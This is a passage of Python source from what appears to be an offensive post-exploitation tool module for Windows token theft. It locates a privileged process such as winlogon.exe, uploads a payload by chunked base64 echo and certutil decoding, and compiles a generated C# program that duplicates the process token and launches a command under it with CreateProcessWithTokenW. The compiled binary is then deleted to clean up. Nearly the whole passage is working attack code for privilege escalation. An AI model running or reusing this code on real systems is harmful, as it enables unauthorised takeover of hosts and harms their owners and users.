        for path in common_paths:
            if "*" in path:
                stdout, _, rc = await self._exec(
                    session,
                    f'dir /b /s "{path}" 2>nul',
                )
                if rc == 0 and stdout and stdout.strip():
                    found_path = stdout.strip().splitlines()[0].strip()
                    return found_path
            else:
                stdout, _, rc = await self._exec(
                    session,
                    f'if exist "{path}" echo FOUND',
                )
                if rc == 0 and stdout and "FOUND" in stdout:
                    return path

        return None

    # ======================================================================
    # Target PID resolution
    # ======================================================================

    async def _find_target_pid(
        self,
        session: Any,
        process_name: str,
        output_lines: list[str],
    ) -> int:
        """Find the PID of a target process for token theft.

        Queries ``tasklist`` to find running instances of the specified
        process and returns the first match's PID.

        Args:
            session:      Active session.
            process_name: Process name to find (e.g. ``winlogon.exe``).
            output_lines: Output accumulator.

        Returns:
            PID of the found process, or 0 if not found.
        """
        proc_safe = sanitize_command_arg(process_name)
        stdout, _, rc = await self._exec(
            session,
            f'tasklist /FO CSV /NH /FI "IMAGENAME eq {proc_safe}"',
        )

        if rc == 0 and stdout:
            processes = parse_tasklist(stdout)
            if processes:
                pid = processes[0]["pid"]
                output_lines.append(
                    f"    [+] Found {process_name} with PID {pid}"
                )
                return pid

        # Try fallback processes
        for fallback in _DEFAULT_TARGET_PROCESSES:
            if fallback.lower() == process_name.lower():
                continue
            fallback_safe = sanitize_command_arg(fallback)
            stdout, _, rc = await self._exec(
                session,
                f'tasklist /FO CSV /NH /FI "IMAGENAME eq {fallback_safe}"',
            )
            if rc == 0 and stdout:
                processes = parse_tasklist(stdout)
                if processes:
                    pid = processes[0]["pid"]
                    output_lines.append(
                        f"    [+] Using fallback: {fallback} PID {pid}"
                    )
                    return pid

        return 0

    # ======================================================================
    # Script upload
    # ======================================================================

    async def _upload_script(
        self,
        session: Any,
        script_content: str,
        use_csharp: bool,
        output_lines: list[str],
    ) -> str | None:
        """Upload the token manipulation script to the target.

        Uploads via the session's upload mechanism, or falls back to
        echo/base64 encoding via the command channel.

        Args:
            session:        Active session.
            script_content: Python or C# script content.
            use_csharp:     If True, generate a C# wrapper instead.
            output_lines:   Output accumulator.

        Returns:
            Remote path to the uploaded script, or ``None``.
        """
        filename = _REMOTE_CS_NAME if use_csharp else _REMOTE_SCRIPT_NAME

        # Get a writable temp directory
        stdout_temp, _, _ = await self._exec(session, "echo %TEMP%")
        temp_dir = stdout_temp.strip() if stdout_temp else r"C:\Windows\Temp"

        remote_path = f"{temp_dir}\\{filename}"

        if use_csharp:
            script_content = self._generate_csharp_wrapper(script_content)

        # Try session upload first
        try:
            import tempfile
            with tempfile.NamedTemporaryFile(
                mode="w", suffix=".py", delete=False,
            ) as tmp:
                tmp.write(script_content)
                local_path = tmp.name

            upload_ok = await session.upload(local_path, remote_path)
            os.unlink(local_path)

            if upload_ok:
                return remote_path
        except Exception:
            pass

        # Fallback: write via echo + base64
        try:
            import base64
            b64_content = base64.b64encode(
                script_content.encode("utf-8"),
            ).decode("ascii")

            # Split into chunks for echo
            chunk_size = 500
            remote_path_safe = sanitize_command_arg(remote_path)
            for i in range(0, len(b64_content), chunk_size):
                chunk = b64_content[i:i + chunk_size]
                redirect = ">" if i == 0 else ">>"
                await self._exec(
                    session,
                    f'echo {chunk}{redirect}"{remote_path_safe}.b64"',
                )

            # Decode base64 to final file
            await self._exec(
                session,
                f'certutil -decode "{remote_path_safe}.b64" '
                f'"{remote_path_safe}" >nul 2>&1',
            )
            await self._exec(
                session,
                f'del /f /q "{remote_path_safe}.b64" 2>nul',
            )

            # Verify the file exists
            stdout_check, _, rc = await self._exec(
                session,
                f'if exist "{remote_path_safe}" echo EXISTS',
            )
            if rc == 0 and stdout_check and "EXISTS" in stdout_check:
                return remote_path

        except Exception as exc:
            output_lines.append(
                f"    [-] Script upload failed: {exc}"
            )

        return None

    # ======================================================================
    # Script execution
    # ======================================================================

    async def _execute_python(
        self,
        session: Any,
        python_path: str,
        script_path: str,
        output_lines: list[str],
    ) -> str | None:
        """Execute a Python script on the target.

        Args:
            session:      Active session.
            python_path:  Path to python.exe on the target.
            script_path:  Path to the uploaded script.
            output_lines: Output accumulator.

        Returns:
            Script stdout output, or ``None`` on failure.
        """
        py_safe = sanitize_command_arg(python_path)
        script_safe = sanitize_command_arg(script_path)

        stdout, stderr, rc = await self._exec(
            session,
            f'"{py_safe}" "{script_safe}" 2>&1',
        )

        if stdout:
            output_lines.append("[*] Script output:")
            for line in stdout.strip().splitlines():
                output_lines.append(f"    {line}")
            return stdout

        if stderr:
            output_lines.append(f"    [-] Script error: {stderr}")

        return None

    async def _execute_csharp(
        self,
        session: Any,
        cs_path: str,
        output_lines: list[str],
    ) -> str | None:
        """Compile and execute a C# script on the target using csc.exe.

        Falls back to the .NET Framework compiler available on all
        Windows systems.

        Args:
            session:      Active session.
            cs_path:      Path to the uploaded .cs file.
            output_lines: Output accumulator.

        Returns:
            Program stdout output, or ``None``.
        """
        # Find csc.exe
        stdout_csc, _, rc = await self._exec(
            session,
            r'dir /b /s "C:\Windows\Microsoft.NET\Framework*\csc.exe" 2>nul',
        )
        if rc != 0 or not stdout_csc:
            output_lines.append("    [-] csc.exe not found")
            return None

        csc_path = stdout_csc.strip().splitlines()[-1].strip()
        exe_path = cs_path.replace(".cs", ".exe")

        cs_safe = sanitize_command_arg(cs_path)
        exe_safe = sanitize_command_arg(exe_path)
        csc_safe = sanitize_command_arg(csc_path)

        # Compile
        stdout_compile, _, rc = await self._exec(
            session,
            f'"{csc_safe}" /nologo /out:"{exe_safe}" "{cs_safe}" 2>&1',
        )
        if rc != 0:
            output_lines.append(
                f"    [-] Compilation failed: {stdout_compile}"
            )
            return None

        # Execute
        stdout_exec, _, rc = await self._exec(
            session,
            f'"{exe_safe}" 2>&1',
        )

        # Cleanup the compiled exe
        await self._exec(
            session,
            f'del /f /q "{exe_safe}" 2>nul',
        )

        if stdout_exec:
            output_lines.append("[*] Program output:")
            for line in stdout_exec.strip().splitlines():
                output_lines.append(f"    {line}")
            return stdout_exec

        return None

    @staticmethod
    def _generate_csharp_wrapper(python_script: str) -> str:
        """Generate a C# P/Invoke wrapper equivalent to the ctypes script.

        This is a simplified C# program that performs token theft using
        the same Win32 API calls as the Python ctypes version.

        Args:
            python_script: The Python ctypes script (used to extract
                          parameters like PID and command).

        Returns:
            C# source code string.
        """
        # Extract PID and command from the Python script
        import re as _re
        pid_match = _re.search(r"target_pid\s*=\s*(\d+)", python_script)
        cmd_match = _re.search(r'command\s*=\s*r?"([^"]+)"', python_script)
        pid = pid_match.group(1) if pid_match else "0"
        cmd = cmd_match.group(1) if cmd_match else "cmd.exe"

        return textwrap.dedent(f'''\
            using System;
            using System.Runtime.InteropServices;

            class TokenHelper
            {{
                [DllImport("kernel32.dll", SetLastError = true)]
                static extern IntPtr OpenProcess(uint access, bool inherit, int pid);

                [DllImport("advapi32.dll", SetLastError = true)]
                static extern bool OpenProcessToken(IntPtr hProc, uint access,
                    out IntPtr hToken);

                [DllImport("advapi32.dll", SetLastError = true)]
                static extern bool DuplicateTokenEx(IntPtr hToken, uint access,
                    IntPtr lpAttr, int impLevel, int tokenType,
                    out IntPtr hNewToken);

                [DllImport("advapi32.dll", SetLastError = true, CharSet = CharSet.Unicode)]
                static extern bool CreateProcessWithTokenW(IntPtr hToken,
                    int dwLogonFlags, string lpAppName, string lpCmdLine,
                    int dwCreationFlags, IntPtr lpEnv, string lpCurDir,
                    ref STARTUPINFO lpSI, out PROCESS_INFORMATION lpPI);

                [DllImport("kernel32.dll")]
                static extern bool CloseHandle(IntPtr hObject);

                [StructLayout(LayoutKind.Sequential, CharSet = CharSet.Unicode)]
                struct STARTUPINFO
                {{
                    public int cb;
                    public string lpReserved;
                    public string lpDesktop;
                    public string lpTitle;
                    public int dwX, dwY, dwXSize, dwYSize;
                    public int dwXCountChars, dwYCountChars;
                    public int dwFillAttribute, dwFlags;
                    public short wShowWindow, cbReserved2;
                    public IntPtr lpReserved2, hStdInput, hStdOutput, hStdError;
                }}

                [StructLayout(LayoutKind.Sequential)]
                struct PROCESS_INFORMATION
                {{
                    public IntPtr hProcess, hThread;
                    public int dwProcessId, dwThreadId;
                }}

                static void Main()
                {{
                    int targetPid = {pid};
                    string command = @"{cmd}";

                    IntPtr hProcess = OpenProcess(0x0400, false, targetPid);
                    if (hProcess == IntPtr.Zero)
                    {{
                        Console.WriteLine("ERROR: OpenProcess failed");
                        return;
                    }}

                    IntPtr hToken;
                    if (!OpenProcessToken(hProcess, 0x000A, out hToken))
                    {{
                        Console.WriteLine("ERROR: OpenProcessToken failed");
                        return;
                    }}

                    IntPtr hNewToken;
                    if (!DuplicateTokenEx(hToken, 0x02000000, IntPtr.Zero, 2, 1,
                        out hNewToken))
                    {{
                        Console.WriteLine("ERROR: DuplicateTokenEx failed");
                        return;
                    }}

                    STARTUPINFO si = new STARTUPINFO();
                    si.cb = Marshal.SizeOf(si);
                    PROCESS_INFORMATION pi;

                    if (CreateProcessWithTokenW(hNewToken, 0, null, command, 0,
                        IntPtr.Zero, null, ref si, out pi))
                    {{
                        Console.WriteLine("SUCCESS: Process created with PID " +
                            pi.dwProcessId);
                    }}
                    else
                    {{
                        Console.WriteLine("ERROR: CreateProcessWithTokenW failed");
                    }}

                    CloseHandle(hNewToken);
                    CloseHandle(hToken);
                    CloseHandle(hProcess);
                }}
            }}
        ''')

    # ======================================================================
    # Utility
    # ======================================================================

    async def _exec(
        self, session: Any, command: str,
    ) -> tuple[str, str, int]:
        """Execute a command and return (stdout, stderr, return_code)."""
        result = await session.execute(command)
        if hasattr(result, "stdout"):
            return (
                result.stdout or "",
                getattr(result, "stderr", "") or "",
                getattr(result, "return_code", 0),
            )
        return (str(result) if result else "", "", 0)
